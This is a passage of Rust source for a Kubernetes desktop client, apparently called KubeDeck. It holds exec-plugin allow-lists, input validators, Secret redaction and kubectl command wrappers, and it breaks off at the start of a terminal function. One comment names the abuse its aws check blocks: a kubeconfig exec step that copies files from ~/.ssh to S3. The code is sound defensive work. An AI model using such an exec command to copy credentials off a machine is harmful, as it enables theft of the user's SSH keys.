// KubeDeck - local Kubernetes desktop client.
//
// SECURITY MODEL (see SECURITY.md):
//  * This process never reads, parses-for-secrets, stores or transmits credentials.
//  * All cluster access is delegated to the user's own `kubectl`, which in turn
//    runs the user's own `aws eks get-token` (exec plugin) on this machine.
//  * No Kubernetes / AWS SDK / HTTP client crates are linked. This binary has no
//    network code at all; the webview CSP forbids any network connection.
//  * Every child process gets a scrubbed environment and a fixed PATH.
//  * kubeconfig exec plugins are allow-listed before kubectl is ever run.
#![cfg_attr(not(debug_assertions), windows_subsystem = "windows")]

mod cost;
mod shell;

use serde::{Deserialize, Serialize};
use serde_json::{json, Value};
use std::collections::HashMap;
use std::io::{Read, Write};
use std::path::{Path, PathBuf};
use std::process::{Child, Command, Stdio};
use std::sync::atomic::{AtomicBool, AtomicU64, Ordering};
use std::sync::mpsc;
use std::sync::{Arc, Mutex};
use std::time::Duration;
use tauri::{AppHandle, Emitter, Manager, State, WebviewUrl, WebviewWindowBuilder};

// ───────────────────────────── constants ─────────────────────────────

/// Directories we are willing to resolve kubectl / aws from. Never CWD, never user PATH.
const BIN_DIRS: &[&str] = &["/opt/homebrew/bin", "/usr/local/bin", "/usr/bin", GCLOUD_BIN_ARM, GCLOUD_BIN_X64];
const GCLOUD_BIN_ARM: &str = "/opt/homebrew/share/google-cloud-sdk/bin";
const GCLOUD_BIN_X64: &str = "/usr/local/share/google-cloud-sdk/bin";
/// Directories an absolute exec-plugin command in a kubeconfig may live in.
const EXEC_DIRS: &[&str] = &[
    "/opt/homebrew/bin", "/usr/local/bin", "/usr/bin", "/usr/local/aws-cli", GCLOUD_BIN_ARM, GCLOUD_BIN_X64,
];
const FIXED_PATH: &str = "/opt/homebrew/bin:/opt/homebrew/share/google-cloud-sdk/bin:/usr/local/bin:/usr/local/share/google-cloud-sdk/bin:/usr/bin:/bin:/usr/sbin:/sbin";
/// Environment variables forwarded to kubectl / aws (nothing else; no AWS keys).
const ENV_PASS: &[&str] = &[
    "HOME", "USER", "LANG", "TMPDIR", "AWS_PROFILE", "AWS_REGION", "AWS_DEFAULT_REGION",
    "AWS_CONFIG_FILE", "AWS_SHARED_CREDENTIALS_FILE", "AWS_SDK_LOAD_CONFIG",
    // Other clouds' CLIs read their own config dirs from HOME; these only matter if YOU set them.
    "AZURE_CONFIG_DIR", "CLOUDSDK_CONFIG", "CLOUDSDK_CORE_PROJECT", "OCI_CLI_CONFIG_FILE",
];
/// Environment variables a kubeconfig exec block may set for the plugin.
const EXEC_ENV_OK: &[&str] =
    &["AWS_PROFILE", "AWS_REGION", "AWS_DEFAULT_REGION", "AWS_SDK_LOAD_CONFIG", "AWS_STS_REGIONAL_ENDPOINTS", "USE_GKE_GCLOUD_AUTH_PLUGIN"];
const MAX_YAML: usize = 2 * 1024 * 1024;

// ───────────────────────────── state ─────────────────────────────

struct Term {
    master: Box<dyn portable_pty::MasterPty + Send>,
    writer: Box<dyn Write + Send>,
    child: Box<dyn portable_pty::Child + Send + Sync>,
    /// Session dir of a local smart terminal (None for `kubectl exec` into a pod).
    dir: Option<PathBuf>,
}

impl Term {
    fn close(mut self) {
        let _ = self.child.kill();
        if let Some(d) = self.dir.take() { let _ = std::fs::remove_dir_all(d); }
    }
}

struct Inner {
    read_only: AtomicBool,
    next_id: AtomicU64,
    children: Mutex<HashMap<u64, Child>>,
    terms: Mutex<HashMap<u64, Term>>,
}

type St = Arc<Inner>;

impl Inner {
    fn new() -> Self {
        Inner {
            read_only: AtomicBool::new(true), // safe by default
            next_id: AtomicU64::new(1),
            children: Mutex::new(HashMap::new()),
            terms: Mutex::new(HashMap::new()),
        }
    }
}

fn ensure_writable(st: &Inner) -> Result<(), String> {
    if st.read_only.load(Ordering::SeqCst) {
        Err("Read-only mode is ON. Turn it off in the header to make changes.".into())
    } else {
        Ok(())
    }
}

async fn blocking<T, F>(f: F) -> Result<T, String>
where
    T: Send + 'static,
    F: FnOnce() -> Result<T, String> + Send + 'static,
{
    tauri::async_runtime::spawn_blocking(f).await.map_err(|e| e.to_string())?
}

// ───────────────────────────── validation ─────────────────────────────

fn is_k8s_name(s: &str) -> bool {
    !s.is_empty()
        && s.len() <= 253
        && !s.starts_with('-')
        && s.chars().all(|c| c.is_ascii_alphanumeric() || "-_.:".contains(c))
}
fn check_name(s: &str) -> Result<(), String> {
    if is_k8s_name(s) { Ok(()) } else { Err(format!("invalid name: {s:?}")) }
}
fn check_ns(s: &str) -> Result<(), String> {
    if s.is_empty() || (s.len() <= 63 && s.chars().all(|c| c.is_ascii_lowercase() || c.is_ascii_digit() || c == '-')) {
        Ok(())
    } else {
        Err(format!("invalid namespace: {s:?}"))
    }
}
fn check_res(s: &str) -> Result<(), String> {
    let ok = !s.is_empty()
        && s.len() <= 253
        && s.chars().all(|c| c.is_ascii_lowercase() || c.is_ascii_digit() || c == '.' || c == '-')
        && s.chars().next().map_or(false, |c| c.is_ascii_alphanumeric());
    if ok { Ok(()) } else { Err(format!("invalid resource: {s:?}")) }
}
fn check_selector(s: &str) -> Result<(), String> {
    if s.len() <= 512
        && !s.starts_with('-')
        && s.chars().all(|c| c.is_ascii_alphanumeric() || "-_./=,!() ".contains(c))
    {
        Ok(())
    } else {
        Err("invalid label selector".into())
    }
}
/// `kind/name` where kind is from a small allow-list.
fn check_target(s: &str, kinds: &[&str]) -> Result<(), String> {
    match s.split_once('/') {
        Some((k, n)) if kinds.contains(&k) && is_k8s_name(n) => Ok(()),
        _ => Err(format!("invalid target: {s:?}")),
    }
}
fn check_port(p: u16, min: u16) -> Result<(), String> {
    if p >= min { Ok(()) } else { Err(format!("port {p} out of range")) }
}

// ───────────────────────────── process helpers ─────────────────────────────

fn find_bin(name: &str) -> Result<PathBuf, String> {
    for d in BIN_DIRS {
        let p = Path::new(d).join(name);
        if p.is_file() {
            return Ok(p);
        }
    }
    Err(format!("{name} not found in {}. Install it (e.g. `brew install {name}`).", BIN_DIRS.join(", ")))
}

/// Command with a scrubbed environment, fixed PATH and no inherited stdin.
fn base_cmd(bin: &Path) -> Command {
    let mut c = Command::new(bin);
    c.env_clear();
    c.env("PATH", FIXED_PATH);
    for k in ENV_PASS {
        if let Ok(v) = std::env::var(k) {
            c.env(k, v);
        }
    }
    c.stdin(Stdio::null());
    c
}

fn kubectl(kc: &Path, ctx: &str) -> Result<Command, String> {
    let mut c = base_cmd(&find_bin("kubectl")?);
    // Only ever a single, explicit kubeconfig file (KUBECONFIG env is cleared above).
    c.arg("--kubeconfig").arg(kc).arg("--context").arg(ctx);
    Ok(c)
}

fn run(mut c: Command, input: Option<&str>) -> Result<String, String> {
    c.stdout(Stdio::piped()).stderr(Stdio::piped());
    if input.is_some() {
        c.stdin(Stdio::piped());
    }
    let mut child = c.spawn().map_err(|e| format!("failed to start process: {e}"))?;
    if let Some(i) = input {
        if let Some(mut si) = child.stdin.take() {
            si.write_all(i.as_bytes()).map_err(|e| e.to_string())?;
        }
    }
    let out = child.wait_with_output().map_err(|e| e.to_string())?;
    if out.status.success() {
        Ok(String::from_utf8_lossy(&out.stdout).into_owned())
    } else {
        let e = String::from_utf8_lossy(&out.stderr).trim().to_string();
        Err(if e.is_empty() { format!("exit status {}", out.status) } else { e })
    }
}

fn next_id(st: &Inner) -> u64 {
    st.next_id.fetch_add(1, Ordering::SeqCst)
}

/// Spawn a long-running kubectl and stream its output as batched events.
fn spawn_stream(app: AppHandle, st: St, mut c: Command, event: &'static str) -> Result<u64, String> {
    c.stdout(Stdio::piped()).stderr(Stdio::piped());
    let mut child = c.spawn().map_err(|e| format!("failed to start process: {e}"))?;
    let out = child.stdout.take();
    let err = child.stderr.take();
    let id = next_id(&st);
    st.children.lock().unwrap_or_else(|e| e.into_inner()).insert(id, child);

    let (tx, rx) = mpsc::channel::<String>();
    fn pump<R: Read + Send + 'static>(r: R, tx: mpsc::Sender<String>, tag: &'static str) {
        std::thread::spawn(move || {
            let mut r = std::io::BufReader::new(r);
            let mut buf = Vec::new();
            loop {
                buf.clear();
                match std::io::BufRead::read_until(&mut r, b'\n', &mut buf) {
                    Ok(0) | Err(_) => break,
                    Ok(_) => {
                        let s = String::from_utf8_lossy(&buf).trim_end_matches(['\r', '\n']).to_string();
                        if tx.send(format!("{tag}{s}")).is_err() {
                            break;
                        }
                    }
                }
            }
        });
    }
    if let Some(o) = out { pump(o, tx.clone(), ""); }
    if let Some(e) = err { pump(e, tx.clone(), "[stderr] "); }
    drop(tx);

    std::thread::spawn(move || {
        while let Ok(first) = rx.recv() {
            let mut batch = vec![first];
            while batch.len() < 500 {
                match rx.try_recv() {
                    Ok(l) => batch.push(l),
                    Err(_) => break,
                }
            }
            let _ = app.emit(event, json!({ "id": id, "lines": batch }));
            std::thread::sleep(Duration::from_millis(30));
        }
        if let Some(mut ch) = st.children.lock().unwrap_or_else(|e| e.into_inner()).remove(&id) {
            let _ = ch.wait();
        }
        let _ = app.emit(&format!("{event}-end"), json!({ "id": id }));
    });
    Ok(id)
}

// ───────────────────────────── config (paths only, no secrets) ─────────────────────────────

#[derive(Serialize, Deserialize, Default)]
struct Cfg {
    paths: Vec<String>,
}

fn home() -> Result<PathBuf, String> {
    std::env::var("HOME").map(PathBuf::from).map_err(|_| "HOME not set".to_string())
}
fn expand(p: &str) -> Result<PathBuf, String> {
    if let Some(rest) = p.strip_prefix("~/") { Ok(home()?.join(rest)) } else { Ok(PathBuf::from(p)) }
}
fn cfg_path(app: &AppHandle) -> Result<PathBuf, String> {
    let d = app.path().app_data_dir().map_err(|e| e.to_string())?;
    std::fs::create_dir_all(&d).map_err(|e| e.to_string())?;
    Ok(d.join("config.json"))
}
fn load_cfg(app: &AppHandle) -> Cfg {
    cfg_path(app)
        .ok()
        .and_then(|p| std::fs::read_to_string(p).ok())
        .and_then(|s| serde_json::from_str(&s).ok())
        .unwrap_or_default()
}
fn save_cfg(app: &AppHandle, cfg: &Cfg) -> Result<(), String> {
    use std::os::unix::fs::OpenOptionsExt;
    let p = cfg_path(app)?;
    let mut f = std::fs::OpenOptions::new()
        .write(true).create(true).truncate(true).mode(0o600)
        .open(p).map_err(|e| e.to_string())?;
    f.write_all(serde_json::to_string_pretty(cfg).map_err(|e| e.to_string())?.as_bytes())
        .map_err(|e| e.to_string())
}

fn kubeconfig_files(app: &AppHandle) -> Vec<PathBuf> {
    let mut v: Vec<PathBuf> = vec![];
    if let Ok(h) = home() {
        let d = h.join(".kube").join("config");
        if d.is_file() { v.push(d); }
    }
    for s in load_cfg(app).paths {
        let Ok(p) = expand(&s) else { continue };
        if p.is_dir() {
            if let Ok(rd) = std::fs::read_dir(&p) {
                for e in rd.flatten() {
                    let fp = e.path();
                    let hidden = e.file_name().to_string_lossy().starts_with('.');
                    let small = e.metadata().map(|m| m.is_file() && m.len() < 1_048_576).unwrap_or(false);
                    if !hidden && small { v.push(fp); }
                }
            }
        } else if p.is_file() {
            v.push(p);
        }
    }
    let mut seen = std::collections::HashSet::new();
    v.into_iter()
        .filter_map(|p| std::fs::canonicalize(&p).ok())
        .filter(|p| seen.insert(p.clone()))
        .collect()
}

// ───────────────────────────── kubeconfig policy ─────────────────────────────

#[derive(Serialize)]
struct CtxInfo {
    name: String,
    cluster: String,
    server: String,
    user: String,
    namespace: String,
    kubeconfig: String,
    current: bool,
    blocked: Option<String>,
    warnings: Vec<String>,
}

/// aws exec plugin: only `aws [flags] eks get-token`. Blocks `aws s3 cp ~/.ssh/... ` style abuse.
fn check_aws_args(args: &[String]) -> Result<(), String> {
    const FLAGS: &[&str] =
        &["--region", "--profile", "--cluster-name", "--cluster-id", "--role-arn", "--role", "--output"];
    let mut pos: Vec<&str> = vec![];
    let mut i = 0;
    while i < args.len() {
        let a = args[i].as_str();
        if a.starts_with('-') {
            let (flag, has_val) = match a.split_once('=') { Some((f, _)) => (f, true), None => (a, false) };
            if !FLAGS.contains(&flag) {
                return Err(format!("aws exec flag {flag} not allowed"));
            }
            if !has_val {
                i += 1;
                if i >= args.len() { return Err("aws exec flag missing value".into()); }
            }
        } else {
            pos.push(a);
        }
        i += 1;
    }
    if pos == ["eks", "get-token"] { Ok(()) } else { Err("aws exec plugin must be `aws eks get-token`".into()) }
}

/// Generic exec-plugin argument check: exact leading positional words, an allow-list of flags,
/// and at most `extra_pos` extra id-like positional values (e.g. a cluster id).
fn check_cli(args: &[String], pos_expected: &[&str], flags: &[&str], extra_pos: usize) -> Result<(), String> {
    let mut pos: Vec<&str> = vec![];
    let mut i = 0;
    while i < args.len() {
        let a = args[i].as_str();
        if a.starts_with('-') {
            let (flag, has_val) = match a.split_once('=') { Some((f, _)) => (f, true), None => (a, false) };
            if !flags.contains(&flag) { return Err(format!("exec flag {flag} not allowed")); }
            if !has_val {
                i += 1;
                if i >= args.len() { return Err("exec flag missing value".into()); }
            }
        } else {
            pos.push(a);
        }
        i += 1;
    }
    if pos.len() < pos_expected.len() || pos.len() > pos_expected.len() + extra_pos || pos[..pos_expected.len()] != *pos_expected {
        return Err("exec plugin arguments are not on the allow-list".into());
    }
    if !pos[pos_expected.len()..].iter().all(|s| s.chars().all(|c| c.is_ascii_alphanumeric() || c == '-' || c == '_' || c == '.')) {
        return Err("exec plugin positional argument has unsupported characters".into());
    }
    Ok(())
}

fn check_exec(user: &Value) -> Result<(), String> {
    if user.pointer("/auth-provider/config/cmd-path").is_some() {
        return Err("auth-provider cmd-path is not allowed".into());
    }
    let Some(ex) = user.get("exec") else { return Ok(()) };
    let cmd = ex.get("command").and_then(|v| v.as_str()).ok_or("exec.command missing")?;
    let base: &str = if cmd.contains('/') {
        let p = Path::new(cmd);
        let dir = p.parent().and_then(|d| d.to_str()).unwrap_or("");
        if !EXEC_DIRS.contains(&dir) {
            return Err(format!("exec command {cmd} is outside trusted directories"));
        }
        p.file_name().and_then(|f| f.to_str()).unwrap_or("")
    } else {
        cmd
    };
    let args: Vec<String> = ex
        .get("args").and_then(|a| a.as_array())
        .map(|a| a.iter().filter_map(|x| x.as_str().map(String::from)).collect())
        .unwrap_or_default();
    if let Some(envs) = ex.get("env").and_then(|e| e.as_array()) {
        for e in envs {
            let n = e.get("name").and_then(|x| x.as_str()).unwrap_or("");
            if !EXEC_ENV_OK.contains(&n) {
                return Err(format!("exec env var {n:?} is not allowed"));
            }
        }
    }
    match base {
        "aws" => check_aws_args(&args),
        "aws-iam-authenticator" if args.first().map(String::as_str) == Some("token") => Ok(()),
        "kubelogin" if args.first().map(String::as_str) == Some("get-token") => Ok(()),
        "gke-gcloud-auth-plugin" => Ok(()),
        // DigitalOcean: doctl kubernetes cluster kubeconfig exec-credential --version=v1beta1 [--context=..] <cluster-id>
        "doctl" => check_cli(&args, &["kubernetes", "cluster", "kubeconfig", "exec-credential"], &["--version", "--context"], 1),
        // Oracle OKE: oci ce cluster generate-token --cluster-id .. --region ..
        "oci" => check_cli(&args, &["ce", "cluster", "generate-token"], &["--cluster-id", "--region", "--profile", "--auth", "--token-version"], 0),
        // OIDC (Dex/Keycloak/Okta for on-prem): kubectl oidc-login get-token ...
        "kubectl" | "kubectl-oidc_login" if args.len() >= 2 && args[0] == "oidc-login" && args[1] == "get-token" => Ok(()),
        "kubectl-oidc_login" if args.first().map(String::as_str) == Some("get-token") => Ok(()),
        other => Err(format!("exec plugin {other:?} is not on the allow-list")),
    }
}

fn analyse(kc: &Path) -> Result<Vec<CtxInfo>, String> {
    // Non-raw `config view`: certificate data / tokens are redacted, never loaded by us.
    let mut c = base_cmd(&find_bin("kubectl")?);
    c.arg("config").arg("view").arg("--kubeconfig").arg(kc).args(["-o", "json"]);
    let v: Value = serde_json::from_str(&run(c, None)?).map_err(|e| e.to_string())?;
    let arr = |k: &str| v.get(k).and_then(|x| x.as_array()).cloned().unwrap_or_default();
    let (ctxs, clusters, users) = (arr("contexts"), arr("clusters"), arr("users"));
    let cur = v.get("current-context").and_then(|x| x.as_str()).unwrap_or("");
    let find = |list: &Vec<Value>, key: &str, name: &str| -> Value {
        list.iter().find(|e| e.get("name").and_then(|n| n.as_str()) == Some(name))
            .and_then(|e| e.get(key)).cloned().unwrap_or(Value::Null)
    };
    let mut perm_warn = None;
    {
        use std::os::unix::fs::PermissionsExt;
        if let Ok(m) = std::fs::metadata(kc) {
            if m.permissions().mode() & 0o077 != 0 {
                perm_warn = Some("kubeconfig is readable by other users (run: chmod 600)".to_string());
            }
        }
    }
    let mut out = vec![];
    for c in ctxs {
        let name = c.get("name").and_then(|x| x.as_str()).unwrap_or("").to_string();
        let ci = c.get("context").cloned().unwrap_or(Value::Null);
        let s = |k: &str| ci.get(k).and_then(|x| x.as_str()).unwrap_or("").to_string();
        let (cluster, user, namespace) = (s("cluster"), s("user"), s("namespace"));
        let cl = find(&clusters, "cluster", &cluster);
        let us = find(&users, "user", &user);
        let mut warnings = vec![];
        if let Some(w) = &perm_warn { warnings.push(w.clone()); }
        if cl.get("insecure-skip-tls-verify").and_then(|x| x.as_bool()) == Some(true) {
            warnings.push("TLS verification disabled for this cluster".into());
        }
        if cl.get("proxy-url").is_some() {
            warnings.push("cluster uses a proxy-url - traffic goes via that proxy".into());
        }
        let blocked = if !is_k8s_ctx(&name) { Some("unsupported characters in context name".to_string()) }
            else { check_exec(&us).err() };
        out.push(CtxInfo {
            current: name == cur,
            server: cl.get("server").and_then(|x| x.as_str()).unwrap_or("").to_string(),
            name, cluster, user, namespace,
            kubeconfig: kc.to_string_lossy().into_owned(),
            blocked, warnings,
        });
    }
    Ok(out)
}

fn is_k8s_ctx(s: &str) -> bool {
    !s.is_empty() && s.len() <= 512 && !s.starts_with('-')
        && s.chars().all(|c| c.is_ascii_alphanumeric() || "-_.:/@".contains(c))
}

#[derive(Deserialize)]
struct Target {
    kubeconfig: String,
    context: String,
}

/// Validate target against known kubeconfig files and the exec allow-list.
fn resolve(app: &AppHandle, t: &Target) -> Result<(PathBuf, String), String> {
    resolve_info(app, t).map(|(kc, ci)| (kc, ci.name))
}
fn resolve_info(app: &AppHandle, t: &Target) -> Result<(PathBuf, CtxInfo), String> {
    if !is_k8s_ctx(&t.context) { return Err("invalid context name".into()); }
    let want = std::fs::canonicalize(&t.kubeconfig).map_err(|e| e.to_string())?;
    if !kubeconfig_files(app).contains(&want) {
        return Err("kubeconfig is not one of the registered files".into());
    }
    let ci = analyse(&want)?.into_iter().find(|c| c.name == t.context).ok_or("context not found in kubeconfig")?;
    if let Some(b) = &ci.blocked { return Err(format!("blocked by policy: {b}")); }
    Ok((want, ci))
}

fn ns_list(c: &mut Command, ns: &str) {
    if ns.is_empty() { c.arg("-A"); } else { c.args(["-n", ns]); }
}
fn ns_one(c: &mut Command, ns: &str) {
    if !ns.is_empty() { c.args(["-n", ns]); }
}

fn sanitize_item(it: &mut Value) {
    if let Some(md) = it.get_mut("metadata").and_then(|m| m.as_object_mut()) {
        md.remove("managedFields");
    }
    if it.get("kind").and_then(|k| k.as_str()) == Some("Secret") {
        for f in ["data", "stringData"] {
            if let Some(o) = it.get_mut(f).and_then(|d| d.as_object_mut()) {
                for (_, v) in o.iter_mut() { *v = Value::String(String::new()); }
            }
        }
        if let Some(a) = it.pointer_mut("/metadata/annotations").and_then(|a| a.as_object_mut()) {
            a.remove("kubectl.kubernetes.io/last-applied-configuration");
        }
    }
}
fn sanitize(v: &mut Value) {
    if let Some(items) = v.get_mut("items").and_then(|i| i.as_array_mut()) {
        for it in items { sanitize_item(it); }
    } else {
        sanitize_item(v);
    }
}

// ───────────────────────────── commands: catalog ─────────────────────────────

#[tauri::command]
async fn tool_status() -> Result<Value, String> {
    blocking(|| {
        let kc = find_bin("kubectl").ok();
        let aws = find_bin("aws").ok();
        let ver = kc.as_ref().and_then(|p| {
            let mut c = base_cmd(p);
            c.args(["version", "--client", "-o", "json"]);
            run(c, None).ok()
        });
        Ok(json!({
            "kubectl": kc.map(|p| p.to_string_lossy().into_owned()),
            "aws": aws.map(|p| p.to_string_lossy().into_owned()),
            "kubectlVersion": ver.and_then(|s| serde_json::from_str::<Value>(&s).ok())
                .and_then(|v| v.pointer("/clientVersion/gitVersion").cloned()),
        }))
    }).await
}

#[tauri::command]
async fn list_contexts(app: AppHandle) -> Result<Value, String> {
    blocking(move || {
        let mut all = vec![];
        let mut errors = vec![];
        for f in kubeconfig_files(&app) {
            match analyse(&f) {
                Ok(v) => all.extend(v),
                Err(e) => errors.push(json!({ "file": f.to_string_lossy(), "error": e })),
            }
        }
        Ok(json!({ "contexts": all, "errors": errors }))
    }).await
}

#[tauri::command]
async fn add_kubeconfig_path(app: AppHandle, path: String) -> Result<(), String> {
    blocking(move || {
        let p = expand(path.trim())?;
        let p = std::fs::canonicalize(&p).map_err(|e| format!("cannot open path: {e}"))?;
        let mut cfg = load_cfg(&app);
        let s = p.to_string_lossy().into_owned();
        if !cfg.paths.contains(&s) { cfg.paths.push(s); }
        save_cfg(&app, &cfg)
    }).await
}

#[tauri::command]
async fn remove_kubeconfig_path(app: AppHandle, path: String) -> Result<(), String> {
    blocking(move || {
        let mut cfg = load_cfg(&app);
        cfg.paths.retain(|p| p != &path);
        save_cfg(&app, &cfg)
    }).await
}

#[tauri::command]
async fn list_saved_paths(app: AppHandle) -> Result<Vec<String>, String> {
    blocking(move || Ok(load_cfg(&app).paths)).await
}

#[tauri::command]
async fn aws_sso_login(profile: String) -> Result<String, String> {
    blocking(move || {
        if profile.is_empty() || profile.len() > 128
            || !profile.chars().all(|c| c.is_ascii_alphanumeric() || "-_.@".contains(c))
            || profile.starts_with('-')
        {
            return Err("invalid profile name".into());
        }
        let mut c = base_cmd(&find_bin("aws")?);
        c.args(["sso", "login", "--profile", profile.as_str()]);
        run(c, None)
    }).await
}

#[tauri::command]
fn set_read_only(state: State<'_, St>, value: bool) {
    state.read_only.store(value, Ordering::SeqCst);
    // Smart terminals pick this up live (their kubectl/helm guard checks a flag file).
    for t in state.terms.lock().unwrap_or_else(|e| e.into_inner()).values() {
        if let Some(d) = &t.dir { let _ = shell::set_ro(d, value); }
    }
}

// ───────────────────────────── commands: read ─────────────────────────────

#[tauri::command]
async fn kcheck(app: AppHandle, target: Target) -> Result<String, String> {
    blocking(move || {
        let (kc, ctx) = resolve(&app, &target)?;
        let mut c = kubectl(&kc, &ctx)?;
        c.args(["get", "--raw", "/version", "--request-timeout=30s"]);
        run(c, None)
    }).await
}

#[tauri::command]
async fn kget(app: AppHandle, target: Target, resource: String, namespace: String, selector: Option<String>) -> Result<Value, String> {
    blocking(move || {
        check_res(&resource)?;
        check_ns(&namespace)?;
        let (kc, ctx) = resolve(&app, &target)?;
        let mut c = kubectl(&kc, &ctx)?;
        c.args(["get", resource.as_str()]);
        ns_list(&mut c, &namespace);
        if let Some(s) = selector.as_deref().filter(|s| !s.is_empty()) {
            check_selector(s)?;
            c.args(["-l", s]);
        }
        c.args(["-o", "json", "--request-timeout=30s"]);
        let mut v: Value = serde_json::from_str(&run(c, None)?).map_err(|e| e.to_string())?;
        sanitize(&mut v);
        Ok(v)
    }).await
}

#[tauri::command]
async fn kyaml(app: AppHandle, target: Target, resource: String, namespace: String, name: String) -> Result<String, String> {
    blocking(move || {
        check_res(&resource)?; check_ns(&namespace)?; check_name(&name)?;
        let (kc, ctx) = resolve(&app, &target)?;
        let mut c = kubectl(&kc, &ctx)?;
        c.args(["get", resource.as_str(), name.as_str()]);
        ns_one(&mut c, &namespace);
        c.args(["-o", "yaml", "--request-timeout=30s"]);
        let y = run(c, None)?;
        if y.lines().any(|l| l == "kind: Secret") {
            return Err("Secrets are not shown as YAML. Use the Secret viewer.".into());
        }
        Ok(y)
    }).await
}

#[tauri::command]
async fn kdescribe(app: AppHandle, target: Target, resource: String, namespace: String, name: String) -> Result<String, String> {
    blocking(move || {
        check_res(&resource)?; check_ns(&namespace)?; check_name(&name)?;
        let (kc, ctx) = resolve(&app, &target)?;
        let mut c = kubectl(&kc, &ctx)?;
        c.args(["describe", resource.as_str(), name.as_str()]);
        ns_one(&mut c, &namespace);
        c.arg("--request-timeout=30s");
        let out = run(c, None)?;
        // `describe secret` lists keys + sizes only, never values.
        Ok(out)
    }).await
}

/// Explicit user action: returns base64 values of one secret.
#[tauri::command]
async fn ksecret(app: AppHandle, target: Target, namespace: String, name: String) -> Result<Value, String> {
    blocking(move || {
        check_ns(&namespace)?; check_name(&name)?;
        let (kc, ctx) = resolve(&app, &target)?;
        let mut c = kubectl(&kc, &ctx)?;
        c.args(["get", "secret", name.as_str()]);
        ns_one(&mut c, &namespace);
        c.args(["-o", "json", "--request-timeout=30s"]);
        let v: Value = serde_json::from_str(&run(c, None)?).map_err(|e| e.to_string())?;
        Ok(v.get("data").cloned().unwrap_or(json!({})))
    }).await
}

#[tauri::command]
async fn ktop(app: AppHandle, target: Target, kind: String, namespace: String) -> Result<String, String> {
    blocking(move || {
        if kind != "nodes" && kind != "pods" { return Err("kind must be nodes or pods".into()); }
        check_ns(&namespace)?;
        let (kc, ctx) = resolve(&app, &target)?;
        let mut c = kubectl(&kc, &ctx)?;
        c.args(["top", kind.as_str()]);
        if kind == "pods" { ns_list(&mut c, &namespace); }
        c.args(["--no-headers", "--request-timeout=30s"]);
        run(c, None)
    }).await
}

// ───────────────────────────── commands: write ─────────────────────────────

#[tauri::command]
async fn kapply(app: AppHandle, state: State<'_, St>, target: Target, yaml: String) -> Result<String, String> {
    let st = state.inner().clone();
    blocking(move || {
        ensure_writable(&st)?;
        if yaml.len() > MAX_YAML { return Err("manifest too large".into()); }
        let (kc, ctx) = resolve(&app, &target)?;
        let mut c = kubectl(&kc, &ctx)?;
        c.args(["apply", "-f", "-", "--request-timeout=30s"]);
        run(c, Some(&yaml))
    }).await
}

#[tauri::command]
async fn kdelete(app: AppHandle, state: State<'_, St>, target: Target, resource: String, namespace: String, name: String) -> Result<String, String> {
    let st = state.inner().clone();
    blocking(move || {
        ensure_writable(&st)?;
        check_res(&resource)?; check_ns(&namespace)?; check_name(&name)?;
        let (kc, ctx) = resolve(&app, &target)?;
        let mut c = kubectl(&kc, &ctx)?;
        c.args(["delete", resource.as_str(), name.as_str()]);
        ns_one(&mut c, &namespace);
        c.arg("--request-timeout=60s");
        run(c, None)
    }).await
}

#[tauri::command]
async fn kscale(app: AppHandle, state: State<'_, St>, target: Target, kind: String, namespace: String, name: String, replicas: u32) -> Result<String, String> {
    let st = state.inner().clone();
    blocking(move || {
        ensure_writable(&st)?;
        let t = format!("{kind}/{name}");
        check_target(&t, &["deployment", "statefulset", "replicaset"])?;
        check_ns(&namespace)?;
        if replicas > 1000 { return Err("replicas out of range".into()); }
        let (kc, ctx) = resolve(&app, &target)?;
        let mut c = kubectl(&kc, &ctx)?;
        c.args(["scale", t.as_str(), "-n", namespace.as_str()]);
        c.arg(format!("--replicas={replicas}"));
        c.arg("--request-timeout=30s");
        run(c, None)
    }).await
}

#[tauri::command]
async fn krestart(app: AppHandle, state: State<'_, St>, target: Target, kind: String, namespace: String, name: String) -> Result<String, String> {
    let st = state.inner().clone();
    blocking(move || {
        ensure_writable(&st)?;
        let t = format!("{kind}/{name}");
        check_target(&t, &["deployment", "statefulset", "daemonset"])?;
        check_ns(&namespace)?;
        let (kc, ctx) = resolve(&app, &target)?;
        let mut c = kubectl(&kc, &ctx)?;
        c.args(["rollout", "restart", t.as_str(), "-n", namespace.as_str(), "--request-timeout=30s"]);
        run(c, None)
    }).await
}

#[tauri::command]
async fn kcordon(app: AppHandle, state: State<'_, St>, target: Target, node: String, cordon: bool) -> Result<String, String> {
    let st = state.inner().clone();
    blocking(move || {
        ensure_writable(&st)?;
        check_name(&node)?;
        let (kc, ctx) = resolve(&app, &target)?;
        let mut c = kubectl(&kc, &ctx)?;
        c.args([if cordon { "cordon" } else { "uncordon" }, node.as_str(), "--request-timeout=30s"]);
        run(c, None)
    }).await
}

// ───────────────────────────── commands: streams ─────────────────────────────

#[tauri::command]
#[allow(clippy::too_many_arguments)]
async fn logs_start(
    app: AppHandle, state: State<'_, St>, target: Target, kind: String, namespace: String, name: String,
    container: Option<String>, tail: u32, previous: bool, follow: bool,
) -> Result<u64, String> {
    let st = state.inner().clone();
    blocking(move || {
        let t = format!("{kind}/{name}");
        check_target(&t, &["pod", "deployment", "statefulset", "daemonset", "job"])?;
        if namespace.is_empty() { return Err("namespace required".into()); }
        check_ns(&namespace)?;
        let (kc, ctx) = resolve(&app, &target)?;
        let mut c = kubectl(&kc, &ctx)?;
        c.args(["logs", t.as_str(), "-n", namespace.as_str(), "--timestamps"]);
        c.arg(format!("--tail={}", tail.min(10_000)));
        c.arg("--max-log-requests=20");
        match container.as_deref().filter(|s| !s.is_empty()) {
            Some(cn) => { check_name(cn)?; c.args(["-c", cn]); }
            None => { c.args(["--all-containers", "--prefix"]); }
        }
        if previous { c.arg("--previous"); }
        if follow { c.arg("-f"); }
        spawn_stream(app, st, c, "log")
    }).await
}

#[tauri::command]
async fn pf_start(
    app: AppHandle, state: State<'_, St>, target: Target, kind: String, namespace: String, name: String,
    local: u16, remote: u16,
) -> Result<u64, String> {
    let st = state.inner().clone();
    blocking(move || {
        let t = format!("{kind}/{name}");
        check_target(&t, &["pod", "svc", "service", "deployment"])?;
        check_ns(&namespace)?;
        check_port(local, 1024)?; check_port(remote, 1)?;
        let (kc, ctx) = resolve(&app, &target)?;
        let mut c = kubectl(&kc, &ctx)?;
        c.args(["port-forward", t.as_str(), "-n", namespace.as_str()]);
        c.arg(format!("{local}:{remote}"));
        c.args(["--address", "127.0.0.1"]); // loopback only, never LAN
        spawn_stream(app, st, c, "pf")
    }).await
}

#[tauri::command]
fn stream_stop(state: State<'_, St>, id: u64) {
    let ch = state.children.lock().unwrap_or_else(|e| e.into_inner()).remove(&id);
    if let Some(mut ch) = ch {
        let _ = ch.kill();
        let _ = ch.wait();
    }
}

#[tauri::command]
async fn term_start(
